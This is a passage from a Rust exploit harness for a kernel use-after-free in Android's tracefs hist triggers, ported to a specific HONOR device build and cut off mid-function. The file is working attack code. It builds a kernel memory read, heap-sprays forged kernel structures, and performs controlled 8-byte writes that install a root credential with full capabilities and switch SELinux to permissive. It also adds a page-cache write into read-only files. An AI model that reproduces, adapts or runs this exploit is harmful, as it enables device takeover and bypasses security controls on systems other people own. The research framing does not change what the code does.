// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 Aoki-Shinshi
// f171 (6.6.118-gf171) adaptation and stage modes:
// Copyright (C) 2026 FatBrother1, 2026-12-06

//! CVE-2026-99235 shell-only (uid 2000) local escalation research harness.
//! Original target: the author's Android 17 / 6.12.58 g142 device.
//! This tree adapts it to the HONOR PTP-AN70 / 6.6.118-gf171 build and adds
//! staged, readback-verified modes.  Authorized security research on a
//! self-owned device only.
//!
//! Chain (unchanged by the adaptation):
//!   1. tracefs 0666: H1 named hist on power/suspend_resume, H2 hist on
//!      kmem/rss_stat with an onmatch synth action.  Deleting H1 frees its
//!      hist_trigger_data; deleting H2 makes unregister_field_var_hists()
//!      dereference the dangling H1->event_file.
//!   2. The freed 2024-byte slot is reclaimed with an AF_UNIX SOCK_DGRAM skb
//!      data buffer (1600 B payload -> kmalloc-2048).  The payload forges a
//!      struct trace_event_file, a trace_event_call whose class->reg is the
//!      real CFI-compatible trace_event_reg() (type hash 0xff9baec2), and a
//!      fake struct tracepoint.  tracepoint_remove_func() ->
//!      tracepoint_update_call() -> __static_call_update() performs one
//!      controlled 8-byte write: *(u64*)tp->static_call_key = tp->iterator.
//!   3. The slot is read back with the 99163 synth-string read (in-process,
//!      no forks) before any trigger: del_h2 is only issued when the forged
//!      file/call/tracepoint bytes are confirmed in place.
//!   4. init_task.tasks is walked to find our task_struct; the fake cred in
//!      the payload copies the shell cred's security/user/user_ns/ucounts/
//!      group_info and sets uid/gid 0 + full caps.
//!   5. Fires (one 8-byte write each):
//!        A: ok_to_free_tracepoints = 0   (release_probes parks payloads)
//!        E: selinux_state.enforcing = 0  (permissive for module loading)
//!        B: task->real_cred = fake cred
//!        C: task->cred      = fake cred  (uid 0, CAP_SYS_MODULE)
//!        R: selinux_state.enforcing = 1  (restore after the load)
//!      On f171 the validated load path is an external manager's
//!      `ksud late-load`; the in-harness raw finit_module path is retained
//!      but unvalidated (see docs/ko.md).
//!
//! Usage: cve99235 <slide_hex> [maxwalk]
//! Env:   CVE99235_MODE=stage0|stage1|stage2|stage3a|stage3b|read
//!        CVE99235_KO overrides the manager LKO path (default below).
//!        CVE99235_KSUD / CVE99235_LOADER select the stage3b loader.
//!        CVE99235_PROFILE selects a strict per-kernel link profile;
//!        CVE99235_RELEASE supplies the exact release used for its check.
//!        With neither profile variable, the original g142 links are used.
//! Exit: 64 normally; 64+errno if module load failed; 70 if the KO is
//!       missing; 78 for a profile/release error (both refuse before writes).

mod profile;

use profile::Profile;
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::os::unix::io::AsRawFd;
use std::os::unix::net::UnixDatagram;

/* ---------------- constants (structure offsets remain BTF-verified) -------- */
const TR: &str = "/sys/kernel/tracing";
const POW: &str = "/sys/kernel/tracing/events/power/suspend_resume/trigger";
const RSS: &str = "/sys/kernel/tracing/events/kmem/rss_stat/trigger";
const SYN: &str = "/sys/kernel/tracing/synthetic_events";
const TRACE: &str = "/sys/kernel/tracing/trace";
const ENABLE: &str = "/sys/kernel/tracing/events/kmem/rss_stat/enable";
const TON: &str = "/sys/kernel/tracing/tracing_on";
const KO: &str = "/data/local/tmp/cve99235-manager-patched.ko";

const CAPFULL: u64 = 0x1ff_ffffffff;
const CRED_OFF: usize = 0x400;

/* task_struct / cred offsets (device BTF) */
const T_CRED: u64 = 0x820;
const T_REAL_CRED: u64 = 0x818;
const T_TASKS: u64 = 0x550;
const T_PID: u64 = 0x618;

/* trace_event_file / call / class / event_trigger_data offsets */
const TEF_CALL: u64 = 0x10;
const TEF_TR: u64 = 0x28;
const TEF_TRIGGERS: u64 = 0x38;
const EVD_LIST: u64 = 0x40;
const EVD_PRIV: u64 = 0x30;
const EVD_CMDOPS: u64 = 0x18;
const EVD_NAMED: u64 = 0x58;
const EVD_NAME: u64 = 0x50;
const HTD_FILE: u64 = 0xE0;
const TEC_CLASS: u64 = 0x10;
const TCLASS_SYSTEM: u64 = 0x0;

const KEV: &str = "hbv";

extern "C" {
    fn mmap(addr: *mut u8, len: usize, prot: i32, flags: i32, fd: i32, off: i64) -> *mut u8;
    fn munmap(addr: *mut u8, len: usize) -> i32;
    fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u8) -> i32;
    fn setsockopt(fd: i32, level: i32, name: i32, val: *const i32, len: u32) -> i32;
    fn fork() -> i32;
    fn setsid() -> i32;
    fn dup2(old: i32, new: i32) -> i32;
    fn pause() -> i32;
    fn _exit(code: i32) -> !;
    fn syscall(num: i64, ...) -> i64;
    fn setxattr(path: *const i8, name: *const i8, value: *const u8, size: usize, flags: i32) -> i32;
}

struct Ctx {
    slide: u64,
    profile: Profile,
}
impl Ctx {
    fn rt(&self, link: u64) -> u64 {
        link.wrapping_add(self.slide)
    }
    fn te_reg(&self) -> u64 {
        self.rt(self.profile.trace_event_reg)
    }
    fn global(&self) -> u64 {
        self.rt(self.profile.global_trace)
    }
    fn named(&self) -> u64 {
        self.rt(self.profile.named_triggers)
    }
    fn thcmd(&self) -> u64 {
        self.rt(self.profile.trigger_hist_cmd)
    }
    fn init_task(&self) -> u64 {
        self.rt(self.profile.init_task)
    }
    fn oktf(&self) -> u64 {
        self.rt(self.profile.ok_to_free_tracepoints)
    }
    fn selinux(&self) -> u64 {
        self.rt(self.profile.selinux_state)
    }
}

/* ---------------- tracefs helpers ---------------- */
fn wf(path: &str, s: &str) {
    if let Ok(mut f) = OpenOptions::new().write(true).open(path) {
        let _ = f.write_all(s.as_bytes());
    }
}
fn wf_trunc(path: &str, s: &str) {
    if let Ok(mut f) = OpenOptions::new()
        .write(true)
        .custom_flags(0x200 /* O_TRUNC */)
        .open(path)
    {
        let _ = f.write_all(s.as_bytes());
    }
}
fn rf(path: &str) -> Vec<u8> {
    fs::read(path).unwrap_or_default()
}

fn pin_cpu(cpu: usize) {
    let mut mask = [0u8; 128];
    mask[cpu / 8] |= 1 << (cpu % 8);
    unsafe {
        sched_setaffinity(0, mask.len(), mask.as_ptr());
    }
}

fn fire_page() {
    unsafe {
        let p = mmap(std::ptr::null_mut(), 0x1000, 1 | 2, 0x02 | 0x20, -1, 0);
        if p as isize != -1 {
            *p = 1;
            munmap(p, 0x1000);
        }
    }
}

/* ---------------- 99163 kernel read, in-process (no forks) ---------------- */
fn kr_batch(addrs: &[u64; 9]) -> Result<[Vec<u8>; 9], String> {
    let saved_en = String::from_utf8_lossy(&rf(ENABLE)).trim().to_string();
    let saved_ton = String::from_utf8_lossy(&rf(TON)).trim().to_string();

    wf(SYN, "!hbv");
    wf(
        SYN,
        "hbv char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 \
         char[] s5 char[] s6 char[] s7 char[] s8",
    );
    wf(RSS, "enable_event:synthetic:hbv");
    let mut hist = String::from("hist:keys=common_pid");
    for (i, a) in addrs.iter().enumerate() {
        hist.push_str(&format!(":p{i}=0x{a:x}"));
    }
    hist.push_str(":onmatch(kmem.rss_stat).hbv(");
    for i in 0..9 {
        hist.push_str(&format!("{}$p{i}", if i == 0 { "" } else { "," }));
    }
    hist.push_str(&format!(") if common_pid == {}", std::process::id()));
    wf(RSS, &hist);

    wf_trunc(TRACE, "");
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    fire_page();
    wf(ENABLE, "0\n");
    wf(TON, "0\n");

    let data = rf(TRACE);
    let marker = b"hbv: ";
    let mut out: Option<[Vec<u8>; 9]> = None;
    if let Some(pos) = data.windows(marker.len()).rposition(|w| w == marker) {
        let line = &data[pos + marker.len()..];
        let mut fields: [Vec<u8>; 9] = Default::default();
        let mut ok = true;
        if line.starts_with(b"s0=") {
            let mut p = 3usize;
            for i in 0..9 {
                let end;
                if i < 8 {
                    let sep = format!(" s{}=", i + 1);
                    match line[p..]
                        .windows(sep.len())
                        .position(|w| w == sep.as_bytes())
                    {
                        Some(q) => {
                            end = p + q;
                            fields[i] = line[p..end].to_vec();
                            p = end + sep.len();
                        }
                        None => {
                            ok = false;
                            break;
                        }
                    }
                } else {
                    end = line[p..]
                        .iter()
                        .position(|&b| b == b'\n')
                        .map(|q| p + q)
                        .unwrap_or(line.len());
                    fields[i] = line[p..end].to_vec();
                }
            }
        } else {
            ok = false;
        }
        if ok {
            out = Some(fields);
        }
    }

    /* cleanup: remove triggers, disable the synth tracepoint, remove event */
    wf(RSS, "!enable_event:synthetic:hbv");
    wf(RSS, &format!("!{hist}"));
    wf(ENABLE, "1\n");
    wf(TON, "1\n");
    wf(RSS, "disable_event:synthetic:hbv");
    fire_page();
    wf(ENABLE, "0\n");
    wf(TON, "0\n");
    wf(RSS, "!disable_event:synthetic:hbv");
    wf(SYN, "!hbv");
    if !saved_en.is_empty() {
        wf(ENABLE, &format!("{saved_en}\n"));
    }
    if !saved_ton.is_empty() {
        wf(TON, &format!("{saved_ton}\n"));
    }

    out.ok_or_else(|| "no hbv event".to_string())
}

fn kr64(a: u64) -> Result<u64, String> {
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = a.wrapping_add(i as u64);
    }
    let mut last = String::new();
    for _ in 0..4 {
        match kr_batch(&addrs) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                return Ok(v);
            }
            Err(e) => {
                last = e;
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
        }
    }
    Err(last)
}

fn compare_window(v0: u64, v1: u8, s: &[Vec<u8>; 9]) -> bool {
    let mut exp = [0u8; 9];
    exp[..8].copy_from_slice(&v0.to_le_bytes());
    exp[8] = v1;
    for i in 0..9 {
        let rest = &exp[i..];
        let actual = &s[i];
        if let Some(z) = rest.iter().position(|&b| b == 0) {
            if actual.len() != z || actual[..z] != rest[..z] {
                return false;
            }
        } else if actual.len() < rest.len() || actual[..rest.len()] != *rest {
            return false;
        }
    }
    true
}

/// verify a 9-byte window at T (v0 at T-8, v1 at T)
fn kv(t: u64, v0: u64, v1: u8) -> bool {
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = t.wrapping_sub(8).wrapping_add(i as u64);
    }
    for _ in 0..4 {
        if let Ok(s) = kr_batch(&addrs) {
            return compare_window(v0, v1, &s);
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    false
}

fn kvp(tag: &str, t: u64, v0: u64, v1: u8) -> bool {
    let r = kv(t, v0, v1);
    eprint!(" {tag}={}", r as u8);
    r
}

/* ---------------- payload ---------------- */
#[derive(Clone, Copy, Default)]
struct OldCred {
    ptr: u64,
    security: u64,
    user: u64,
    user_ns: u64,
    ucounts: u64,
    group: u64,
}

fn p64(b: &mut [u8], off: usize, v: u64) {
    b[off..off + 8].copy_from_slice(&v.to_le_bytes());
}
fn p32(b: &mut [u8], off: usize, v: u32) {
    b[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

fn build_payload(
    ctx: &Ctx,
    pay: u64,
    h3t: u64,
    t: u64,
    v: u64,
    old: &OldCred,
    with_cred: bool,
) -> Vec<u8> {
    let mut b = vec![0u8; 1600];
    let g = ctx.global();
    p64(&mut b, 0x0E0, pay + 0x100); /* hist_data->event_file */
    /* fake trace_event_file @0x100 */
    p64(&mut b, 0x110, pay + 0x200);
    p64(&mut b, 0x128, g);
    p64(&mut b, 0x138, h3t + EVD_LIST);
    p64(&mut b, 0x140, h3t + EVD_LIST);
    p32(&mut b, 0x148, 0x41); /* ENABLED|SOFT_DISABLED */
    p32(&mut b, 0x154, 1); /* sm_ref */
    p32(&mut b, 0x158, 1); /* tm_ref */
    /* fake trace_event_call @0x200 */
    p64(&mut b, 0x210, pay + 0x300);
    p64(&mut b, 0x218, pay + 0x580);
    p32(&mut b, 0x260, 0x10); /* TRACE_EVENT_FL_TRACEPOINT */
    /* fake class @0x300 */
    p64(&mut b, 0x300, pay + 0x540); /* system "zzz" */
    p64(&mut b, 0x308, pay + 0x5F0); /* probe */
    p64(&mut b, 0x318, ctx.te_reg()); /* reg */
    p64(&mut b, 0x330, pay + 0x3A0); /* fields list */
    p64(&mut b, 0x338, pay + 0x3A0);
    /* fake ftrace_event_field "val" @0x3A0 */
    p64(&mut b, 0x3A0, pay + 0x330);
    p64(&mut b, 0x3A8, pay + 0x330);
    p64(&mut b, 0x3B0, pay + 0x560); /* name "val" */
    p64(&mut b, 0x3B8, pay + 0x570); /* type "int" */
    p32(&mut b, 0x3C0, 0);
    p32(&mut b, 0x3C4, 16);
    p32(&mut b, 0x3C8, 4);
    p32(&mut b, 0x3CC, 1);
    p32(&mut b, 0x3D0, 0);
    /* fake tracepoint @0x580 */
    p64(&mut b, 0x580, pay + 0x520); /* name "qqq" */
    p64(&mut b, 0x598, t); /* static_call_key */
    p64(&mut b, 0x5A8, v); /* iterator */
    p64(&mut b, 0x5C8, pay + 0x10); /* funcs array */
    /* fake funcs array @0x10 */
    p64(&mut b, 0x010, pay + 0x5F0);
    p64(&mut b, 0x018, pay + 0x100);
    p32(&mut b, 0x020, 0);
    p64(&mut b, 0x028, 0);
    b[0x520..0x524].copy_from_slice(b"qqq\0");
    b[0x540..0x544].copy_from_slice(b"zzz\0");
    b[0x560..0x564].copy_from_slice(b"val\0");
    b[0x570..0x574].copy_from_slice(b"int\0");
    if with_cred {
        p64(&mut b, CRED_OFF + 0x00, 4); /* usage */
        p64(&mut b, CRED_OFF + 0x30, CAPFULL);
        p64(&mut b, CRED_OFF + 0x38, CAPFULL);
        p64(&mut b, CRED_OFF + 0x40, CAPFULL);
        p64(&mut b, CRED_OFF + 0x48, CAPFULL);
        p64(&mut b, CRED_OFF + 0x50, CAPFULL);
        p64(&mut b, CRED_OFF + 0x80, old.security);
        p64(&mut b, CRED_OFF + 0x88, old.user);
        p64(&mut b, CRED_OFF + 0x90, old.user_ns);
        p64(&mut b, CRED_OFF + 0x98, old.ucounts);
        p64(&mut b, CRED_OFF + 0xA0, old.group);
    }
    b
}

fn verify_slot(
    ctx: &Ctx,
    pay: u64,
    h3t: u64,
    t: u64,
    v: u64,
    old: &OldCred,
    with_cred: bool,
) -> bool {
    let g = ctx.global();
    let mut ok = true;
    ok &= kvp("ef", pay + 0x0E8, pay + 0x100, 0);
    ok &= kvp("call", pay + 0x118, pay + 0x200, 0);
    ok &= kvp("tr", pay + 0x130, g, 0);
    ok &= kvp(
        "trig",
        pay + 0x140,
        h3t + EVD_LIST,
        ((h3t + EVD_LIST) & 0xff) as u8,
    );
    ok &= kvp("tp", pay + 0x220, pay + 0x580, 0);
    ok &= kvp("flag", pay + 0x268, 0x10, 0);
    ok &= kvp("probe", pay + 0x310, pay + 0x5F0, 0);
    ok &= kvp("reg", pay + 0x320, ctx.te_reg(), 0);
    ok &= kvp("sckey", pay + 0x5A0, t, 0);
    ok &= kvp("iter", pay + 0x5B0, v, 0);
    ok &= kvp("funcs", pay + 0x5D0, pay + 0x10, 0);
    ok &= kvp("arr", pay + 0x18, pay + 0x5F0, ((pay + 0x100) & 0xff) as u8);
    if with_cred {
        ok &= kvp("usage", pay + CRED_OFF as u64 + 0x08, 4, 0);
        ok &= kvp("uid", pay + CRED_OFF as u64 + 0x10, 0, 0);
        ok &= kvp("euid", pay + CRED_OFF as u64 + 0x20, 0, 0);
        ok &= kvp("fsuid", pay + CRED_OFF as u64 + 0x28, 0, 0);
        ok &= kvp("capperm", pay + CRED_OFF as u64 + 0x40, CAPFULL, 0xff);
        ok &= kvp("capeff", pay + CRED_OFF as u64 + 0x48, CAPFULL, 0xff);
        ok &= kvp(
            "sec",
            pay + CRED_OFF as u64 + 0x88,
            old.security,
            (old.user & 0xff) as u8,
        );
        ok &= kvp(
            "user",
            pay + CRED_OFF as u64 + 0x90,
            old.user,
            (old.user_ns & 0xff) as u8,
        );
        ok &= kvp(
            "ns",
            pay + CRED_OFF as u64 + 0x98,
            old.user_ns,
            (old.ucounts & 0xff) as u8,
        );
        ok &= kvp(
            "ucounts",
            pay + CRED_OFF as u64 + 0xA0,
            old.ucounts,
            (old.group & 0xff) as u8,
        );
        ok &= kvp("grp", pay + CRED_OFF as u64 + 0xA8, old.group, 0);
    }
    eprintln!();
    ok
}

/* ---------------- walks ---------------- */
fn named_h1(ctx: &Ctx) -> Result<u64, String> {
    let head = ctx.named();
    let mut node = kr64(head)?;
    for _ in 0..24 {
        if node == head || (node >> 48) != 0xffff {
            break;
        }
        let td = node.wrapping_sub(EVD_NAMED);
        let namep = kr64(td + EVD_NAME)?;
        if namep == 0 {
            return Err("named trigger without name".into());
        }
        let mut addrs = [0u64; 9];
        for (i, x) in addrs.iter_mut().enumerate() {
            *x = namep.wrapping_add(i as u64);
        }
        let s = kr_batch(&addrs)?;
        let name: Vec<u8> = s.iter().map(|f| f.first().copied().unwrap_or(0)).collect();
        if name.starts_with(b"name=h1x") && kr64(td + EVD_CMDOPS)? == ctx.thcmd() {
            return kr64(td + EVD_PRIV);
        }
        node = kr64(td + EVD_NAMED)?;
    }
    Err("h1 named trigger not found".into())
}

fn find_fpower(ctx: &Ctx, pay: u64) -> Result<u64, String> {
    let fp = kr64(pay + HTD_FILE)?;
    if (fp >> 48) != 0xffff {
        return Err("bad F_power".into());
    }
    let call = kr64(fp + TEF_CALL)?;
    let class = kr64(call + TEC_CLASS)?;
    let sysp = kr64(class + TCLASS_SYSTEM)?;
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = sysp.wrapping_add(i as u64);
    }
    let s = kr_batch(&addrs)?;
    let sys: Vec<u8> = s.iter().map(|f| f.first().copied().unwrap_or(0)).collect();
    if !sys.starts_with(b"power") {
        return Err("F_power system mismatch".into());
    }
    Ok(fp)
}

fn find_h3(ctx: &Ctx, fp: u64, pay: u64) -> Result<u64, String> {
    let h = fp + TEF_TRIGGERS;
    let mut node = kr64(h + 8)?; /* tail */
    for _ in 0..48 {
        if node == h || (node >> 48) != 0xffff {
            break;
        }
        let td = node.wrapping_sub(EVD_LIST);
        let prv = kr64(td + EVD_PRIV)?;
        let cops = kr64(td + EVD_CMDOPS)?;
        if cops == ctx.thcmd() && prv != pay && kr64(prv + HTD_FILE)? == fp {
            return Ok(td);
        }
        node = kr64(node + 8)?;
    }
    Err("h3 trigger not found".into())
}

fn find_task(ctx: &Ctx, maxwalk: usize) -> Result<u64, String> {
    let head = ctx.init_task() + T_TASKS;
    let mypid = std::process::id();
    for _restart in 0..10 {
        let mut node = match kr64(head + 8) {
            Ok(n) => n,
            Err(_) => continue,
        };
        for _ in 0..maxwalk {
            if node == head {
                break;
            }
            if (node >> 48) != 0xffff {
                break;
            }
            let task = node.wrapping_sub(T_TASKS);
            let mut addrs = [0u64; 9];
            for (i, x) in addrs.iter_mut().enumerate() {
                *x = if i < 8 {
                    node + 8 + i as u64
                } else {
                    task + T_PID
                };
            }
            let s = match kr_batch(&addrs) {
                Ok(s) => s,
                Err(_) => break,
            };
            let mut prev = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                prev |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            if prev == 0xdead000000000100 || prev == 0xdead000000000122 || (prev >> 48) != 0xffff {
                break;
            }
            let pidb = s[8].first().copied().unwrap_or(0);
            if pidb == (mypid & 0xff) as u8 {
                if let Ok(pid) = kr64(task + T_PID) {
                    if pid as u32 == mypid {
                        eprintln!("task=0x{task:x}");
                        return Ok(task);
                    }
                }
            }
            node = prev;
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    Err("task walk failed".into())
}

/* ---------------- prep / fire ---------------- */
struct Prep {
    pay: u64,
    h3t: u64,
    h2: String,
    _tx: UnixDatagram,
    _rx: UnixDatagram,
}

enum VKind {
    Fixed(u64),
    Cred, /* pay + CRED_OFF */
}

fn do_prep(
    ctx: &Ctx,
    old: &OldCred,
    name: &str,
    t: u64,
    vkind: VKind,
    with_cred: bool,
    maxwalk: usize,
) -> Result<Prep, String> {
    eprintln!("== prep {name} T=0x{t:x}");
    if wf_ok(POW, "hist:name=h1x:keys=common_pid").is_err() {
        return Err("H1 create failed".into());
    }
    let pay = match named_h1(ctx) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("walk h1 failed");
            return Err(e);
        }
    };
    let fp = match find_fpower(ctx, pay) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("walk F_power failed");
            return Err(e);
        }
    };
    let h2cmd = format!(
        "hist:name={}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
        name
    );
    if wf_ok(RSS, &h2cmd).is_err() {
        return Err("H2 create failed".into());
    }
    let h3t = match find_h3(ctx, fp, pay) {
        Ok(h) => h,
        Err(e) => {
            eprintln!("walk h3 failed");
            let _ = wf_ok(RSS, &format!("!{h2cmd}"));
            let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
            return Err(e);
        }
    };
    eprintln!("PAY=0x{pay:x} H3T=0x{h3t:x}");
    let v = match vkind {
        VKind::Fixed(v) => v,
        VKind::Cred => pay + CRED_OFF as u64,
    };
    let pl = build_payload(ctx, pay, h3t, t, v, old, with_cred);
    let (tx, rx) = UnixDatagram::pair().map_err(|e| format!("socketpair: {e}"))?;
    let big: i32 = 16 << 20;
    unsafe {
        setsockopt(tx.as_raw_fd(), 1, 7, &big, 4); /* SO_SNDBUF */
        setsockopt(rx.as_raw_fd(), 1, 8, &big, 4); /* SO_RCVBUF */
    }
    wf_ok(POW, "!hist:name=h1x:keys=common_pid").map_err(|_| "del_h1 failed")?;
    let mut made = 0usize;
    let mut ok = false;
    for round in 1..=4 {
        for _ in 0..512 {
            match tx.send(&pl) {
                Ok(n) if n == pl.len() => made += 1,
                _ => break,
            }
        }
        eprintln!("round {round} made={made} verify:");
        ok = verify_slot(ctx, pay, h3t, t, v, old, with_cred);
        if ok {
            break;
        }
    }
    let _ = maxwalk;
    if !ok {
        let _ = wf_ok(RSS, &format!("!{h2cmd}"));
        let _ = wf_ok(POW, "!hist:keys=common_pid:synthetic_val=val");
        let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
        return Err("slot not verified".into());
    }
    Ok(Prep {
        pay,
        h3t,
        h2: name.to_string(),
        _tx: tx,
        _rx: rx,
    })
}

fn do_fire(p: &Prep) {
    let cmd = format!(
        "!hist:name={}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
        p.h2
    );
    eprintln!("fire {} ...", p.h2);
    wf(RSS, &cmd);
}

fn wf_ok(path: &str, s: &str) -> Result<(), ()> {
    match OpenOptions::new().write(true).open(path) {
        Ok(mut f) => match f.write_all(s.as_bytes()) {
            Ok(_) => Ok(()),
            Err(_) => Err(()),
        },
        Err(_) => Err(()),
    }
}

fn cleanup_start() {
    for name in ["h2a", "h2b", "h2c", "h2e", "h2p", "h2r", "h2x", "h2y"] {
        wf(
            RSS,
            &format!(
                "!hist:name={name}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)"
            ),
        );
    }
    wf(POW, "!hist:keys=common_pid:synthetic_val=val");
    wf(POW, "!hist:name=h1x:keys=common_pid");
}

fn read_old_cred(ctx: &Ctx, task: u64) -> Result<OldCred, String> {
    let cred = kr64(task + T_CRED)?;
    eprintln!("old_cred=0x{cred:x}");
    Ok(OldCred {
        ptr: cred,
        security: kr64(cred + 0x80)?,
        user: kr64(cred + 0x88)?,
        user_ns: kr64(cred + 0x90)?,
        ucounts: kr64(cred + 0x98)?,
        group: kr64(cred + 0xA0)?,
    })
}

/* ---------------- page-cache write verification ---------------------------
 * Minimal check of the 99490-style page-cache write with this harness's
 * arbitrary 8-byte write: leak a fresh pipe's bufs (kmem raw trace), splice
 * one byte so pipe_buffer[0] holds a page-cache page, fire
 * flags = PIPE_BUF_FLAG_CAN_MERGE (0x10) at bufs+0x18, write through the
 * pipe and read the merged bytes back from the file's page cache.
 * ------------------------------------------------------------------------ */
const KMEM_EVS: [&str; 3] = ["kmem:kmalloc", "kmem:kmem_cache_alloc", "kmem:kfree"];

/// The rss_stat trigger's enable_event/disable_event entries are *actions*:
/// they run when the trigger event fires, so a page-fault kick is required
/// after registering them (the 99490 engine did the same with trace::kick()).
fn wf_kmem_enable() {
    for ev in KMEM_EVS {
        wf(RSS, &format!("!enable_event:{ev}"));
        wf(RSS, &format!("enable_event:{ev}"));
    }
    fire_page();
}
fn wf_kmem_disable() {
    for ev in KMEM_EVS {
        wf(RSS, &format!("disable_event:{ev}"));
    }
    fire_page();
    for ev in KMEM_EVS {
        wf(RSS, &format!("!disable_event:{ev}"));
        wf(RSS, &format!("!enable_event:{ev}"));
    }
}

fn read_raw_cpu(cpu: usize) -> Vec<u8> {
    use std::io::Read;
    let mut out = Vec::new();
    if let Ok(mut f) = OpenOptions::new()
        .read(true)
        .custom_flags(0x800 /* O_NONBLOCK: 0o4000 */)
        .open(format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw"))
    {
        let mut buf = [0u8; 65536];
        loop {
            match f.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => {
                    out.extend_from_slice(&buf[..n]);
                    if out.len() > (8 << 20) {
                        break;
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                Err(_) => break,
            }
        }
    }
    out
}

/// (pid, ptr, bytes_req) from one 4 KiB ring page.
fn parse_kmem_page(buf: &[u8], base: usize) -> Vec<(u32, u64, u64)> {
    let mut out = Vec::new();
    if base + 16 > buf.len() {
        return out;
    }
    let commit = u64::from_le_bytes(buf[base + 8..base + 16].try_into().unwrap()) as usize;
    let mut o = base + 16;
    let end = (base + 16 + commit).min(base + 4096).min(buf.len());
    while o + 4 <= end {
        let hdr = u32::from_le_bytes(buf[o..o + 4].try_into().unwrap());
        let tl = (hdr & 31) as usize;
        let td = hdr >> 5;
        let mut data = false;
        let total;
        if tl == 29 {
            if td == 0 || o + 8 > end {
                break;
            }
            total = 4 + u32::from_le_bytes(buf[o + 4..o + 8].try_into().unwrap()) as usize;
        } else if tl == 30 || tl == 31 {
            total = 8;
        } else if tl == 0 {
            if o + 8 > end {
                break;
            }
            total = 4 + u32::from_le_bytes(buf[o + 4..o + 8].try_into().unwrap()) as usize;
            data = true;
        } else {
            total = 4 + tl * 4;
            data = true;
        }
        let p = o + if tl == 0 { 8 } else { 4 };
        let payload_end = o + total;
        if data && total >= 28 && p + 24 <= payload_end && p + 24 <= end {
            let pid = u32::from_le_bytes(buf[p + 4..p + 8].try_into().unwrap());
            let ptr = u64::from_le_bytes(buf[p + 16..p + 24].try_into().unwrap());
            let req = if p + 40 <= payload_end && p + 40 <= end {
                u64::from_le_bytes(buf[p + 24..p + 32].try_into().unwrap())
            } else {
                0
            };
            out.push((pid, ptr, req));
        }
        if total < 4 {
            break;
        }
        o += total;
    }
    out
}

fn leak_pipe_bufs(me: u32) -> Option<([i32; 2], u64)> {
    wf_kmem_enable();
    wf_trunc(TRACE, "");
    wf(TON, "1\n");
    let mut fds = [0i32; 2];
    let r = unsafe { syscall(59, fds.as_mut_ptr() as i64, 0i64, 0i64) };
    wf(TON, "0\n");
    wf_kmem_disable();
    if r != 0 {
        return None;
    }
    let mut found = None;
    let mut seen = 0usize;
    let mut total_bytes = 0usize;
    for cpu in 0..8 {
        let buf = read_raw_cpu(cpu);
        total_bytes += buf.len();
        let mut base = 0;
        while base + 4096 <= buf.len() {
            for (pid, ptr, req) in parse_kmem_page(&buf, base) {
                if req == 640 && (ptr >> 48) == 0xffff {
                    seen += 1;
                }
                if pid == me && req == 640 && (ptr >> 48) == 0xffff {
                    found = Some(ptr);
                }
            }
            base += 4096;
        }
    }
    eprintln!("leak: pipe2_rc={r} raw_bytes={total_bytes} req640_seen={seen} found={found:?}");
    found.map(|p| (fds, p))
}

fn read_at(f: &mut std::fs::File, off: usize, len: usize) -> Option<Vec<u8>> {
    use std::os::unix::fs::FileExt;
    let mut v = vec![0u8; len];
    f.read_exact_at(&mut v, off as u64).ok().map(|_| v)
}

fn run_pagecache(ctx: &Ctx, maxwalk: usize) -> ! {
    // CVE99235_PW_FILE/OFF/DATA: generic page-cache write to an existing
    // read-only file at a page-unaligned offset (e.g. libbase hook/cave).
    let pw_file = std::env::var("CVE99235_PW_FILE").unwrap_or_default();
    let custom = !pw_file.is_empty();
    let test_path: String = if custom {
        pw_file
    } else {
        "/data/local/tmp/cve99235-dptest".into()
    };
    let off: usize = if custom {
        usize::from_str_radix(
            std::env::var("CVE99235_PW_OFF")
                .unwrap_or_default()
                .trim_start_matches("0x"),
            16,
        )
        .unwrap_or(0)
    } else {
        0x20
    };
    let payload: Vec<u8> = if custom {
        let h = std::env::var("CVE99235_PW_DATA").unwrap_or_default();
        let b: Vec<char> = h.trim().chars().collect();
        let mut v = Vec::with_capacity(b.len() / 2);
        let mut i = 0;
        while i + 1 < b.len() {
            let pair: String = b[i..i + 2].iter().collect();
            v.push(u8::from_str_radix(&pair, 16).unwrap_or(0));
            i += 2;
        }
        v
    } else {
        b"P3PAGECACHE".to_vec()
    };
    if off == 0 || off % 4096 == 0 || (off % 4096) + payload.len() > 4096 || payload.is_empty() {
        eprintln!(
            "PAGECACHE_WRITE=fail(bad off/len) off=0x{off:x} len={}",
            payload.len()
        );
        std::process::exit(2);
    }
    eprintln!(
        "pagewrite: file={test_path} off=0x{off:x} len={}",
        payload.len()
    );
    let me = std::process::id();
    let old = OldCred::default();

    wf(SYN, "cc_99235 int val");

    /* A: park payloads (ok_to_free_tracepoints = 0). */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            v & !0xff
